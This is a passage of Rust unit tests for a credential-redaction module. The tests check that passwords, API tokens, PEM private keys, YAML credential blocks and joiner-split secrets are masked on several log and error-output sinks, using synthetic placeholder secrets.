            p36_goes(text, secret, "auth-param");
        }
        p36_stays("passphrase: ~ x: 1");
        p36_stays("the passphrase: null");
        p36_stays("passphrase: # set later");
        // A key at the very end of the text has no value (and no out-of-bounds read).
        p36_stays("x password:");
        p36_stays("x passphrase: ");
        // Only `passphrase` reads a bare value: `token: required` is prose (s9).
        p36_stays("token: required, my_secret: later, credential: later");
    }

    /// r554b M2: colon-form SGR sub-parameters are a CSI boundary, and an OSC title right before
    /// a key does not glue to it on the stderr line.
    #[test]
    fn p36r2_colon_sgr_and_osc_title_are_boundaries() {
        for text in [
            "\x1b[38:5:196mtoken=Zq7vK9mP2xT ok",
            "\x1b[38:2::255:0:0mapi_key=Zq7vK9mP2xT ok",
            "\x1b[4:3mpwd=Zq7vK9mP2xT ok",
            "\x1b]0;title\x07credential=Zq7vK9mP2xT ok",
            "\x1b]0;t\x1b\\api_key=Zq7vK9mP2xT ok",
            "\x1b]2;build\x07token=Zq7 ok",
        ] {
            p36_goes(text, "Zq7", "auth-param");
        }
        // A key an earlier mask on the line swallowed still masks its own value there.
        let line = scrub_one_line(
            "x-api-key: wWE4wff2T~y5zTNUtm7kj  status=done\tpwd=${HOME}BUd-73 extra",
        );
        assert!(!line.contains("BUd-73"), "{line:?}");
    }

    // ---- chela#440 / chela#541 residuals (P40) ------------------------------------------------

    /// chela#440: the two exact-output pins of the removed r4b test, restored: an unquoted
    /// `KEY=` header with its body on the same line, and a bare header glued to its body.
    #[test]
    fn p40_pem_exact_output_pins() {
        let h = "-----BEGIN PRIVATE KEY-----";
        let e = "-----END PRIVATE KEY-----";
        let text = format!("KEY={h} {R5_BODY} {R5_BODY}\nnext\n");
        assert_eq!(credential_scrub(&text), format!("KEY={PEM_NO_END_MARKER}"));
        assert_eq!(r5_segmented(&text), "KEY=[REDACTED:private-key]");
        let text = format!("KEY={h} {R5_BODY} {R5_BODY} {e} after\n");
        assert_eq!(
            credential_scrub(&text),
            "KEY=[REDACTED:private-key] after\n"
        );
        let text = format!("{h}{R5_BODY}\n{R5_BODY}\n");
        assert_eq!(credential_scrub(&text), PEM_NO_END_MARKER);
        let text = format!("x {h}{R5_BODY}\n{R5_BODY}\n{e}\nafter\n");
        assert_eq!(credential_scrub(&text), "x [REDACTED:private-key]\nafter\n");
        assert_eq!(r5_segmented(&text), "x [REDACTED:private-key]\nafter\n");
    }

    /// chela#440 (#377): a nested mapping or list under a credential key is masked whole on the
    /// multi-line sinks, as the one-line sinks always did; the next key stays.
    #[test]
    fn p40_nested_yaml_under_a_credential_key_is_masked() {
        for (text, secret) in [
            ("password:\n  correct: horse\nnext: ok", "horse"),
            (
                "password:\n  minLength: 12\n  requireDigit: true\nnext: ok",
                "12",
            ),
            (
                "secret:\n  name: Zq7vK9\n  type: Opaque\nnext: ok",
                "Zq7vK9",
            ),
            ("db_password:\n  file: Zq7vK9\nnext: ok", "Zq7vK9"),
            ("token:\n- Zq7vK9\n- b\nnext: ok", "Zq7vK9"),
            ("x:\n  password:\n    correct: horse\n  next: ok", "horse"),
        ] {
            hidden(text, secret);
            assert!(pattern_scrub(text).contains("next: ok"), "{text:?}");
        }
        assert_eq!(pattern_scrub("secrets:\n  db: x"), "secrets:\n  db: x");
        assert_eq!(pattern_scrub("password:\nnext: ok"), "password:\nnext: ok");
    }

    /// chela#440 (#377): a `password: |` block gives ONE marker when its value is placed on a
    /// sink's output by alignment (main's own marker for `|` joins the block's span): the
    /// adjacent-span merge of [`spans_from_origin`].
    #[test]
    fn p40_block_scalar_placed_by_alignment_gives_one_marker() {
        for text in [
            "password: |\n  hunter2long\n  morelines\nnext: ok\n",
            "secret: >-\n  Zq7vK9mP2xT\nnext: ok\n",
        ] {
            let main = only_rules(Only::Main, || pattern_scrub(text));
            let spans = spans_by_alignment(text, &main, block_spans(text, true)).0;
            let out = replace_spans(&main, spans);
            assert_eq!(out.matches("[REDACTED:").count(), 1, "{text:?} -> {out:?}");
            assert!(out.ends_with("\nnext: ok\n"), "{out:?}");
        }
        // A marker of a different source range is not joined: two values, two markers.
        let text = "a password=Zq7 b\nsecret: |\n  Zq8vK9\nnext: ok\n";
        let main = only_rules(Only::Main, || pattern_scrub(text));
        let spans = spans_by_alignment(text, &main, block_spans(text, true)).0;
        let out = replace_spans(&main, spans);
        assert_eq!(out.matches("[REDACTED:").count(), 2, "{out:?}");
        assert!(out.contains(" b\nsecret: "), "{out:?}");
    }

    /// chela#541 (from #554): after the exempt `input('Password: ')` shape, a later bare YAML
    /// credential value on the line is masked (main's old mask ran to the line end); prose with
    /// no call before it stays.
    #[test]
    fn p40_bare_value_after_a_call_string_is_masked() {
        for (text, secret) in [
            (
                "password = input('Password: ') secret: Zq7vK9mP2xT ok",
                "Zq7vK9mP2xT",
            ),
            (
                "password = input('Password: ')  token: Zq7vK9mP2xT",
                "Zq7vK9mP2xT",
            ),
            (
                r#"x = getpass("Token: "); api_key: Zq7vK9mP2xT"#,
                "Zq7vK9mP2xT",
            ),
            ("a\npassword = input('Password: '), my_secret: Zq7 b", "Zq7"),
        ] {
            p36_goes(text, secret, "auth-param");
        }
        p36_stays("token: required, my_secret: later, credential: later");
        // The next line is another line on the multi-line sinks (one-line sinks join it).
        let text = "password = input('Password: ')\ntoken: required";
        assert_eq!(pattern_scrub(text), text);
        p36_stays("f(x) 'a') token: required");
        p36_stays("password = input('Password: ') secret: null");
    }

    /// chela#541 (from #554): after the exempt `input('Password: ')` shape, a spaced
    /// `name = "v"` under a credential key masks its quoted value; an unquoted right side (a
    /// call, a name), a comparison, and a spaced `=` with no call before it stay, as on main.
    #[test]
    fn p40_spaced_assignment_after_a_call_string_is_masked() {
        for (text, secret) in [
            (
                r#"password = input('Password: ') ok, api_key = "Zq7vK9mP2xT" ok"#,
                "Zq7vK9mP2xT",
            ),
            ("x = getpass(\"Token: \"); token = 'Zq7'", "Zq7"),
            (
                "password = input('Password: '); DB_PASSWORD  =\t\"Zq7 x\"",
                "Zq7 x",
            ),
            (
                r#"{"c":"p = input('P: '); api_key = \"Zq7vK9mP2xT\""}"#,
                "Zq7vK9mP2xT",
            ),
        ] {
            p36_goes(text, secret, "auth-param");
        }
        for text in [
            "password = input('Password: ')",
            "password = input('Password: '); token = get_token()",
            "password = input('Password: '); api_key = KEY_FROM_ENV",
            "password = input('Password: '); if password == \"\" {",
            "password = input('Password: '); api_key = \"\"",
            "password = input('Password: '); max_tokens = \"12\"",
            "password = 'x'",
            "x = 1; api_key = \"Zq7vK9mP2xT\"",
        ] {
            p36_stays(text);
        }
    }

    /// chela#541 (from #554): a `?sig=`/`?key=`/`api_key=` value does not swallow a credential key
    /// glued to it by a quote; that key's value (here starting with `}`) is masked too.
    #[test]
    fn p40_glued_quote_before_a_credential_key_ends_the_value() {
        for key in ["?sig=", "?key=", "&sig=", " api_key=", " token="] {
            for glue in [r#"\""#, "\"", "'"] {
                let text = format!("u{key}$abc{glue}token={glue}}}Zq7vK9mP2xT rest");
                p36_goes(&text, "Zq7vK9mP2xT", "auth-param");
                p36_goes(&text, "$abc", "auth-param");
            }
        }
        // A quote that opens no credential key stays part of the value (round 3 glue), and a
        // glued `name=` string that is no credential key does not take what follows.
        p36_goes("api_key=ab\"cd\"ef tail", "ab\"cd\"ef", "auth-param");
        p36_goes("token=password='Zq7' tail", "Zq7", "auth-param");
        assert_eq!(
            pattern_scrub("api_key=x\"ab=\"}tail"),
            "api_key=[REDACTED:auth-param]}tail"
        );
    }

    /// chela#541: a key inside an earlier masked value still reads its own value when that
    /// runs past the earlier one's end: inside a bare `key:` scalar, and inside a short masked
    /// value that holds a `=` (the superset rows of the P40 generator).
    #[test]
    fn p40_a_key_inside_a_masked_value_reads_its_own_value() {
        for (text, secret) in [
            ("f('a') secret: Zq7 my_token=\"Zq8 x: Zq9\"", "Zq9"),
            ("Pwd:\"secret=\")apikey=\" Zq9", "Zq9"),
            (
                "x-amz-signature=$abc\\\"Pwd=\\\"}Zq8 rest passphrase=\"$abc'apikey=\\\"}Zq9 rest",
                "Zq9",
            ),
        ] {
            p36_goes(text, secret, "auth-param");
            assert!(!pattern_scrub(text).contains("Zq8"), "{text:?}");
        }
    }

    /// chela#541 (from #554), Low test gap: the `${HOME}` boundary of [`is_path_value`]: the
    /// end or a separator must follow it.
    #[test]
    fn p40_home_reference_needs_a_boundary() {
        assert!(is_path_value(b"${HOME}"));
        assert!(is_path_value(b"${HOME}/src"));
        assert!(is_path_value(b"${HOME}\\src"));
        assert!(!is_path_value(b"${HOME}x"));
        assert!(!is_path_value(b"${HOMEx}/a"));
        assert!(!is_path_value(b"$HOMEx"));
        p36_stays("PWD=${HOME}/src");
        p36_goes("PWD=${HOME}Zq7", "Zq7", "auth-param");
    }

    /// chela#541 (from #554), Low test gap: [`spans_from_origin`] merges overlapping and touching
    /// source spans into one run with the first span's label.
    #[test]
    fn p40_spans_from_origin_merges_adjacent_source_spans() {
        let text = "abcdefgh";
        let org: Org = (0..text.len() as u32).map(|i| (i, i + 1)).collect();
        let span = |r: Range<usize>, l: &str| Span {
            range: r,
            label: l.to_string(),
            known: false,
        };
        let out = spans_from_origin(
            text,
            &org,
            &[],
            vec![span(4..6, "b"), span(1..4, "a")],
            true,
        );
        assert_eq!(out.len(), 1, "{out:?}");
        assert_eq!((out[0].range.clone(), out[0].label.as_str()), (1..6, "a"));
        let out = spans_from_origin(
            text,
            &org,
            &[],
            vec![span(1..3, "a"), span(4..6, "b")],
            true,
        );
        assert_eq!(out.len(), 2, "{out:?}");
    }

    /// chela#541 item 6: a credential split by ZWNJ or ZWJ is masked on the one-line sink (it
    /// was shown whole, joiner and all); benign Thai and emoji keep their joiners. On the
    /// provider error line no joiner is shown, and a known value they split is still redacted.
    #[test]
    fn p40_joiner_split_credential_is_masked_on_the_line() {
        let key = format!("sk-ant-api03-{}", "Zq7vK9mP2xTa".repeat(3));
        let gh = format!("ghp_{}", "M".repeat(36));
        for z in ['\u{200C}', '\u{200D}'] {
            for (k, at) in [(&key, 16), (&gh, 10), (&key, 4)] {
                let text = format!("key {}{z}{} end", &k[..at], &k[at..]);
                let out = scrub_one_line(&text);
                assert!(
                    !out.contains("vK9mP2") && !out.contains("MMMMMMMM"),
                    "{out:?}"
                );
                assert!(
                    out.starts_with("key [REDACTED:") && out.ends_with(" end"),
                    "{out:?}"
                );
                assert_eq!(scrub_one_line(&out), out);
            }
        }
        let benign = "ไทย 👨\u{200D}💻 a\u{200C}b — ok";
        assert_eq!(scrub_one_line(benign), benign);
        let line = format!(
            "anthropic returned 401: {{\"error\":{{\"message\":\"bad a\u{200C}b {}\u{200D}{} xs3cr\u{200C}etvalue\"}}}}",
            &key[..16],
            &key[16..]
        );
        let redact = |t: &str| t.replace("s3cretvalue", "[REDACTED:K]");
        let out = error_message_line(&line, &redact).expect("json body");
        assert!(!out.contains(is_joiner), "{out:?}");
        assert!(
            !out.contains("vK9mP2") && !out.contains("s3cret"),
            "{out:?}"
        );
        assert!(out.contains("bad ab [REDACTED:"), "{out:?}");
    }

    /// The provider error line as the caller builds it (`text.rs`): the shortened JSON
    /// message, else the whole line scrubbed.
    fn p40_error_line(message: &str, redact: &dyn Fn(&str) -> String) -> String {
        let body = serde_json::json!({ "error": { "message": message } });
        let line = redact(&format!("anthropic returned 401: {body}"));
        error_message_line(&line, redact).unwrap_or_else(|| scrub_one_line(&line))
    }

    /// PR 567 fix round 1 (C1): a ZWNJ/ZWJ inside a value no longer hides the key glued
    /// after it. The joiner-folded spans join main's spans; they are never masked first.
    #[test]
    fn p40_joiner_split_value_never_hides_the_next_key() {
        for (text, secrets) in [
            (
                "api_key=QYG9rEhT\u{200C}password: |\n  QQhNkrGEqYgBrwo\nnext: ok",
                &["QYG9rEhT", "QQhNkrGEqYgBrwo"][..],
            ),
            (
                "glpat-QSad7SGOzQSad7SGOz\u{200D}token: >\n  QmofdZOu4fMJ\n  QU4iej3ss4x\nnext: ok",
                &["QSad7SGOz", "QmofdZOu4fMJ", "QU4iej3ss4x"],
            ),
            (
                "prompt('secret:') gpg_passphrase=Q3UxPmL8\u{200C}pwd: |\n  QxLtY5A\n  QhbyNNA\nnext: ok",
                &["Q3UxPmL8", "QxLtY5A", "QhbyNNA"],
            ),
            (
                "token=\"Zq7\u{200D}vK9mP2xTa\"password: Wq8nL3rT5y",
                &["vK9mP2xTa", "Wq8nL3rT5y"],
            ),
            (
                "token=\\\"Zq7\u{200D}vK9mP2xTa\\\"password: Wq8nL3rT5y",
                &["vK9mP2xTa", "Wq8nL3rT5y"],
            ),
            (
                "token='Zq7\u{200D}vK9mP2xTa'password: Wq8nL3rT5y",
                &["vK9mP2xTa", "Wq8nL3rT5y"],
            ),
        ] {
            let out = scrub_one_line(text);
            for secret in secrets {
                assert!(!out.contains(secret), "{text:?} -> {out:?}");
            }
            assert!(out.ends_with("next: ok") || !text.contains("next"), "{out:?}");
            assert_eq!(scrub_one_line(&out), out, "fixed point {text:?}");
        }
        let none = |t: &str| t.to_string();
        for (message, secret) in [
            (
                "Token= QLnAtbvf4Tj\u{200D}passphrase='\"Qx5e8rlNPl1AS1X\"}",
                "Qx5e8rlNPl1AS1X",
            ),
            (
                "Authorization: Digest username=\"Q9N3\u{200C}Unn}input('Password: ') passwd\":\"QtyaS12ED6q;",
                "QtyaS12ED6q",
            ),
        ] {
            let out = p40_error_line(message, &none);
            assert!(!out.contains(secret), "{message:?} -> {out:?}");
        }
    }

    /// PR 567 fix round 1 (M2): a key split by a joiner is read whole on the one-line sink
    /// (main showed `pa<ZWJ>ssword=v`); benign joiner text stays as it was.
    #[test]
    fn p40_joiner_split_key_is_masked_on_the_line() {
        for z in ['\u{200C}', '\u{200D}'] {
            let text = format!("pa{z}ssword=Qq7P3LZqRR2QT9 end");
            let out = scrub_one_line(&text);
            assert!(!out.contains("Qq7P3LZq"), "{out:?}");
            assert!(out.ends_with(" end"), "{out:?}");
        }
        for benign in [
            "ไทย 👨\u{200D}💻 a\u{200C}b — ok",
            "क्\u{200D}ष token: required",
        ] {
            assert_eq!(scrub_one_line(benign), benign);
        }
    }

    /// PR 567 fix round 1 (C2): a dropped spaced-`=` match consumes nothing, so the key after
    /// it still reads its value (`password = token=v`), on every sink.
    #[test]
    fn p40_spaced_assignment_never_hides_the_next_key() {
        for (text, secret) in [
            ("password = token=Zq7vK9mP2xTabc rest", "Zq7vK9mP2xTabc"),
            ("password =token=Zq7vK9mP2xTabc rest", "Zq7vK9mP2xTabc"),
            ("secret = api_key=$Zq7vK9mP2xT rest", "Zq7vK9mP2xT"),
            (
                "set password =  passphrase=Zq7vK9mP2xT\"x rest",
                "Zq7vK9mP2xT",
            ),
            (
                "x = input('Password: ') ; password = token=Zq7vK9mP2xT",
                "Zq7vK9mP2xT",
            ),
            // A value only the after-call rule reads: its own scan resumes after the key too.
            (
                "x = input('Password: ') ; password = secret: Zq7vK9mP2xT ok",
                "Zq7vK9mP2xT",
            ),
        ] {
            hidden(text, secret);
        }
    }

    /// PR 567 fix round 1 (M1 of r567a): the re-read of the keys in a masked value adds
    /// masks only; a value it reads past 256 bytes never takes back main's mask of a later key.
    #[test]
    fn p40_inner_key_reread_never_hides_a_later_key() {
        let text = format!(
            "_token: '$API_KEY: \"on='{}'pwd: Q3Pz signature=\"QxN9Z7vK3m",
            "a-b./".repeat(50)
        );
        // Past 256 bytes the inner key stays visible, as on main (r567b L3).
        for n in [200, 240] {
            let text = format!("u?sig=${}\\\"token=\\\"}}Zq7vK9mP2xT", "a".repeat(n));
            hidden(&text, "Zq7vK9mP2xT");
        }
        // (Not a fixed point: a second pass folds the lone `"` between the two markers.)
        for out in [pattern_scrub(&text), scrub_one_line(&text)] {
            assert!(!out.contains("QxN9Z7vK3m"), "{out:?}");
        }
    }

    /// PR 567 fix round 1: the call-string window ([`after_call_string`]) reaches 256 bytes
    /// back on the key's line, and no further.
    #[test]
    fn p40_after_call_string_window_is_256_bytes() {
        let at = |pad: usize| {
            format!(
                "x = input('Password: '){}; token: Zq7vK9mP2xT ok",
                " ".repeat(pad)
            )
        };
        // The key stands 200 bytes after the call: masked.
        p36_goes(&at(200 - 23), "Zq7vK9mP2xT", "auth-param");
        // 300 bytes after it: prose, as on main.
        let far = at(300);
        assert_eq!(pattern_scrub(&far), far);
        // Only the extra producer reads it: rule A's own pass, as before, does not.
        let near = at(10);
        assert_eq!(without_extras(|| pattern_scrub(&near)), near);
    }

    /// PR 567 fix round 1 (M1 of r567b): a list at the key's own indent is masked through its
    /// LAST item, whichever item holds the secret.
    #[test]
    fn p40_same_indent_list_is_masked_through_its_last_item() {
        let text = "token:\n- a\n- Zq7vK9second\n- Zq8third\nnext: ok";
        for secret in ["Zq7vK9second", "Zq8third"] {
            hidden(text, secret);
        }
        assert_eq!(
            pattern_scrub(text),
            "token:\n[REDACTED:auth-param]\nnext: ok"
        );
    }

    /// PR 567 fix round 1 (M2 of r567b): the error line drops ZWJ as well as ZWNJ, after the
    /// redaction, and a known value they split is masked once joined.
    #[test]
    fn p40_error_line_drops_both_joiners_after_redaction() {
        let redact = |t: &str| t.replace("s3cretvalue", "[REDACTED:K]");
        for z in ['\u{200C}', '\u{200D}'] {
            let out = p40_error_line(&format!("bad a{z}b xs3cr{z}etvalue end"), &redact);
            assert!(!out.contains(is_joiner), "{out:?}");
            assert!(out.contains("bad ab x[REDACTED:K] end"), "{out:?}");
        }
    }

    /// A deterministic document of credential-ish pieces for the superset property:
    /// `(text, secrets)`. Secrets avoid the letters of marker text, so a 4-gram of one never
    /// matches a marker.
    fn p40_doc(seed: &mut u64) -> (String, Vec<String>) {
        const KEYS: [&str; 16] = [
            "password",
            "token",
            "api_key",
            "secret",
            "passphrase",
            "pwd",
            "x-amz-signature",
            "Token",
            "client_secret",
            "access_token",
            "Authorization: Bearer ",
            "Authorization: Digest username=",
            "?sig=",
            "&key=",
            "glpat-",
            "ghp_",
        ];
        const SEPS: [&str; 32] = [
            "=",
            " = ",
            " =",
            ": ",
            ":\"",
            "=\"",
            "='",
            "\":\"",
            "\\\"",
            "\"",
            "'",
            "}",
            ")",
            "; ",
            " ",
            "\u{200C}",
            "\u{200D}",
            "\n",
            "\n  ",
            "\n- ",
            ": |\n  ",
            ": >\n  ",
            ":\n  ",
            ":\n- ",
            "input('Password: ') ",
            "f('a') ",
            "$",
            "\\n",
            "\x1b[31m",
            "x: ",
            "${",
            "-----BEGIN RSA PRIVATE KEY-----\n",
        ];
        const ALPHABET: &[u8] = b"BFGJKLQVWXYZ23456789";
        let mut next = |n: usize| {
            *seed ^= *seed << 13;
            *seed ^= *seed >> 7;
            *seed ^= *seed << 17;
            (*seed % n as u64) as usize
        };
        let (mut text, mut secrets) = (String::new(), Vec::new());
        for _ in 0..4 + next(9) {
            match next(3) {
                0 => text.push_str(KEYS[next(KEYS.len())]),
                1 => text.push_str(SEPS[next(SEPS.len())]),
                _ => {
                    let len = 8 + next(30);
                    let s: String = (0..len)
                        .map(|_| ALPHABET[next(ALPHABET.len())] as char)
                        .collect();
                    // Sometimes split by a joiner, sometimes past the 256-byte re-read bound.
                    match next(6) {
                        0 => text.push_str(&format!("{}\u{200D}{}", &s[..4], &s[4..])),
                        1 => text.push_str(&format!("{}{s}", "a-b./".repeat(52))),
                        _ => text.push_str(&s),
                    }
                    secrets.push(s);
                }
            }
        }
        (text, secrets)
    }

    /// The 4-grams of `secrets` that `head` shows and `base` does not.
    fn p40_leaks(head: &str, base: &str, secrets: &[String]) -> Vec<String> {
        secrets
            .iter()
            .flat_map(|s| (0..s.len().saturating_sub(3)).map(move |i| &s[i..i + 4]))
            .filter(|w| head.contains(w) && !base.contains(w))
            .map(str::to_string)
            .collect()
    }

    type P40Sink<'a> = dyn Fn(&str) -> String + 'a;

    /// PR 567 fix round 1: the structural property behind every PR 567 rule. On a fixed seed
    /// list, each sink masks a superset of what it masks with those rules off
    /// ([`without_extras`], the code before them): `pattern_spans` byte for byte, and on every
    /// sink no 4-gram of a secret shows that the code before hid.
    #[test]
    fn p40_new_rules_only_add_masks_on_every_sink() {
        let bytes = |spans: Vec<Span>| {
            let mut set = std::collections::BTreeSet::new();
            for s in spans {
                set.extend(s.range);
            }
            set
        };
        let unjoined = |t: String| t.replace(is_joiner, "");
        // Two documents the out-of-repo generator found while the block rule's spans were
        // still placed before the one-line New loop read the line.
        let found = [
            (
                "print('a') access_token=\\\"QxN1\\npassphrase: >-\n  QxQL/L\n  more\nclient_secret:\n  sub: Qx-LXXQKx919Mb\n^[[31mpassphrase:Qx-aa\u{85}\x1b[31mtoken=Qxx1MZL21+3q2qL+a9\tglpat-QxxXK-b2bQxQxQxQxQxQxQxQxQxQxQxQxQxQxQxQxQxQx;^[[31mapi_key=\\\"$abc'password=]QxL--KLxZ7_ rest",
                &["QxN1", "QxQL/L", "Qx-LXXQKx919Mb", "Qx-aa", "Qxx1MZL21+3q2qL+a9", "QxL--KLxZ7_"][..],
            ),
            (
                "\x1b[31mtoken:Qxz)x-amz-signature:Qx-++dbQNQN}glpat-QxZQZxMa2MqQxQxQxQxQxQxQxQxQxQxQxQxQxQ\tdb_password:\n- QxZQ3x\nx_credential:\n  sub: QxKbLXbM\nnext: ok\nx=1 password = input('Password: ') apikey='QxX20c\x0cx = getpass(\"Token: \"); PWD = Qxa_Zxa-22M_\u{85}",
                &["QxZQ3x", "QxKbLXbM", "QxX20c", "Qxa_Zxa-22M_", "Qx-++dbQNQN"],
            ),
        ];
        let mut docs: Vec<(String, Vec<String>)> = found
            .iter()
            .map(|(t, s)| (t.to_string(), s.iter().map(|s| s.to_string()).collect()))
            .collect();
        let mut seed = 0;
        for start in [1_u64, 7, 41, 541, 567, 440, 2026, 99_991] {
            seed = start;
            docs.extend((0..120).map(|_| p40_doc(&mut seed)));
        }
        for (text, secrets) in docs {
            // The caller knows the first secret (a registered value).
            let first = secrets.first().cloned().unwrap_or_default();
            let known = |t: &str| {
                if first.is_empty() {
                    t.to_string()
                } else {
                    t.replace(&first, "[REDACTED:K]")
                }
            };
            let (head, base) = (
                pattern_spans(&text),
                without_extras(|| pattern_spans(&text)),
            );
            let (head, base) = (bytes(head), bytes(base));
            assert!(head.is_superset(&base), "pattern_spans {text:?}");
            let sinks: [(&str, &P40Sink<'_>); 5] = [
                ("pattern_scrub", &pattern_scrub),
                ("credential_scrub", &credential_scrub),
                ("carry", &|t: &str| {
                    credential_scrub_carry(t, &mut PemCarry::Clear)
                }),
                ("scrub_one_line", &scrub_one_line),
                ("error_line", &|t: &str| unjoined(p40_error_line(t, &known))),
            ];
            for (name, sink) in sinks {
                let (h, b) = (sink(&text), without_extras(|| sink(&text)));
                let leaks = p40_leaks(&h, &b, &secrets);
                assert!(leaks.is_empty(), "{name} {text:?}\nhead {h:?}\nbase {b:?}");
            }
        }
        assert_ne!(seed, 0);
    }

    /// PR 567 review (mutant E/MJ): a nested YAML list under a credential key inside a JSON
    /// string (escaped line breaks) is masked like the raw one.
    #[test]
    fn p44_json_escaped_nested_yaml_is_masked() {
        let text = r#"{"m":"token:\n- Zq7vK9mP2xT\n- Zq8nL3rT5y\nnext: ok"}"#;
        for out in [pattern_scrub(text), scrub_one_line(text)] {
            assert!(
                !out.contains("Zq7vK9") && !out.contains("Zq8nL3"),
                "{out:?}"
            );
            assert!(out.contains(r"\nnext: ok"), "{out:?}");
        }
    }

    /// PR 567 review (mutant G/ME): a credential a joiner splits is masked on the line through
    /// its last byte.
    #[test]
    fn p44_joiner_split_value_is_masked_through_its_last_byte() {
        for z in ['\u{200C}', '\u{200D}'] {
            let text = format!("ghp_Zq7vK9mP2x{z}TabcdefghijklmnopqrsZ end");
            assert_eq!(scrub_one_line(&text), "[REDACTED:github-token] end");
        }
    }

    /// PR 567 review (mutant A): only a call string that closes with the quote it opened with
    /// (`f('a')`) makes the bare value after it a value; `f('a")` does not.
    #[test]
    fn p44_call_string_closes_with_its_own_quote() {
        for (open, close) in [("'", "\""), ("\"", "'")] {
            let text = format!("print({open}a{close}) secret: Zq7vK9mP2xT ok");
            assert_eq!(pattern_scrub(&text), text);
            let text = format!("print({open}a{open}) secret: Zq7vK9mP2xT ok");
            assert!(!pattern_scrub(&text).contains("Zq7vK9"), "{text:?}");
        }
    }

    /// PR 567 review M2: a PR 567 mask that swallows the JSON close no longer costs the
    /// provider error line its shortening; the short line hides what the whole line hides.
    #[test]
    fn p44_error_line_is_shortened_after_an_extra_mask() {
        let none = |t: &str| t.to_string();
        for message in [
            "password = input('Password: ') secret: Zq7vK9mP2xT ok",
            "f('a') token: Zq7vK9mP2xT tail",
        ] {
            let body = serde_json::json!({ "error": { "message": message } });
            let line = format!("anthropic returned 401: {body}");
            let out = error_message_line(&line, &none).expect("shortened");
            assert!(!out.contains("Zq7vK9") && !out.contains("error"), "{out:?}");
            assert!(out.starts_with("anthropic returned 401: "), "{out:?}");
            // The short line hides every byte the code before PR 567 hid.
            let base = without_extras(|| error_message_line(&line, &none)).expect("short");
            assert!(shows_no_more(&out, &base), "{out:?} / {base:?}");
        }
        // A short line from the line before them that would show what the whole line hides
        // is not kept.
        let message = format!(
            "u?key=${}'auth_token=' V0676L6K9O0U9UMY0L rest",
            "a".repeat(200)
        );
        let line = format!(
            "anthropic returned 401: {}",
            serde_json::json!({ "message": message })
        );
        let out = error_message_line(&line, &none).unwrap_or_else(|| scrub_one_line(&line));
        assert!(!out.contains("V0676L6K9"), "{out:?}");
        // When that short line shows more, but not with its message masked, that is shown.
        let message = "%3Fsig%3D$aaa\"_token=\"Z022SQXGI14Y29F205 rest | Authorization: Digest username=\"u\", response=\"QZ2HXV3GPZ3\"";
        let line = format!(
            "anthropic returned 401: {}",
            serde_json::json!({ "detail": message })
        );
        assert_eq!(
            error_message_line(&line, &none).as_deref(),
            Some("anthropic returned 401: [REDACTED:unaligned]")
        );
    }
}

#[cfg(test)]
mod p51_final_mask_tests {
    use super::*;

    fn square(kind: &str, body: usize) -> String {
        format!(
            "sq0{kind}-{}",
            &"Zq7vK9mP2xT-ab_cdefghijKLMNopqrstuvwxyz0123"[..body]
        )
    }

    fn docker(body: usize) -> String {
        format!(
            "dckr_{}_{}",
            "pat",
            &"Kv9wPq2RtZ7mXa4L_x-yzABCDEFGH"[..body]
        )
    }

    /// chela#512: each shape from its minimum length up is masked, one below is not; a run
    /// longer than the format and a key name glued to the end stay as written.
    /// r592b L2 pins: the `\\uXXXX` boundary, the key cut only before a separator, and the
    /// writer's flush on drop.
    /// Raw writes go out a whole line at a time, and a drop with nothing held does not touch
    /// the inner writer (a stalled stderr another thread holds must not block teardown).
    #[test]
    fn p51_final_mask_writer_lines_out_now_and_idle_drop_is_silent() {
        use std::cell::RefCell;
        use std::rc::Rc;
        #[derive(Clone, Default)]
        struct Shared(Rc<RefCell<(Vec<u8>, usize)>>);
        impl std::io::Write for Shared {
            fn write(&mut self, buf: &[u8]) -> std::io::Result<usize> {
                self.0.borrow_mut().0.extend_from_slice(buf);
                Ok(buf.len())
            }
            fn flush(&mut self) -> std::io::Result<()> {
                self.0.borrow_mut().1 += 1;
                Ok(())
            }
        }
        let shared = Shared::default();
        let mut w = FinalMaskWriter::new(shared.clone());
        std::io::Write::write_all(&mut w, b"one\nhalf").expect("write");
        assert_eq!(
            shared.0.borrow().0,
            b"one\n",
            "a whole line goes out at once"
        );
        drop(w);
        assert_eq!(*shared.0.borrow(), (b"one\nhalf".to_vec(), 1));
        drop(FinalMaskWriter::new(shared.clone()));
        assert_eq!(shared.0.borrow().1, 1, "an idle drop does not flush");
    }

    #[test]
    fn p51_final_mask_pins_escape_key_cut_and_drop() {
        let body22 = "Ab1Cd2Ef3Gh4Ij5Kl6Mn7O";
        assert_eq!(
            final_mask(&format!("x\\u200bsq0atp-{body22}")),
            "x\\u200b[REDACTED:square-token]"
        );
        let docker = format!("dckr_pat_{body22}token");
        assert_eq!(
            final_mask(&format!("{docker}!")),
            "[REDACTED:docker-token]!"
        );
        assert_eq!(
            final_mask(&format!("{docker}=v")),
            "[REDACTED:docker-token]token=v"
        );
        let mut sink = Vec::new();
        {
            let mut w = FinalMaskWriter::new(&mut sink);
            std::io::Write::write_all(&mut w, format!("k dckr_pat_{body22}").as_bytes())
                .expect("write");
        }
        assert_eq!(
            String::from_utf8(sink).expect("utf-8"),
            "k [REDACTED:docker-token]"
        );
    }

    #[test]
    fn p51_child_output_withholds_text_the_final_write_masked() {
        use std::borrow::Cow;
        assert!(matches!(
            child_output("boom", true, "x"),
            Cow::Borrowed("boom")
        ));
        assert_eq!(
            child_output("a [REDACTED:docker-token]b", false, "child-fatal"),
            "[REDACTED:child-fatal]"
        );
        assert_eq!(
            child_output("[REDACTED:square-token]", false, "c"),
            "[REDACTED:c]"
        );
        // A window cut inside a marker: any non-empty proper suffix at its start.
        for start in [
            "-token]\nAIzaSy",
            "]\nkey",
            "ED:square-token] z",
            "docker-token]",
            // r592a2 L1: the window right after `[` (the longest proper suffix).
            "REDACTED:docker-token]9LmZ",
            "REDACTED:square-token]x",
        ] {
            assert_eq!(child_output(start, true, "c"), "[REDACTED:c]", "{start}");
            assert_eq!(
                child_output(start, false, "c"),
                start,
                "whole text: {start}"
            );
        }
        assert_eq!(child_output("token: x", true, "c"), "token: x");
    }

    /// chela#512 r592b2 M1: a Square/Docker match ends before another credential's prefix
    /// inside it, so a reader of the finished output (the TUI's own scrub) still sees that
    /// credential whole; inside the shape's minimum the run is left as written (as on main).
    #[test]
    fn p51_final_mask_ends_before_a_glued_credential_prefix() {
        let docker = "dckr_pat_gEpt-BMODhisOR6eZL8X";
        for glued in [
            "ghp_0mICcbOPAboghq7Lx2Rw",
            "github_pat_11AbCdEf0123456789",
            "AIzaSyAbCd",
            "xoxb-12345",
        ] {
            let text = format!("{docker}{glued} z");
            assert_eq!(
                final_mask(&text),
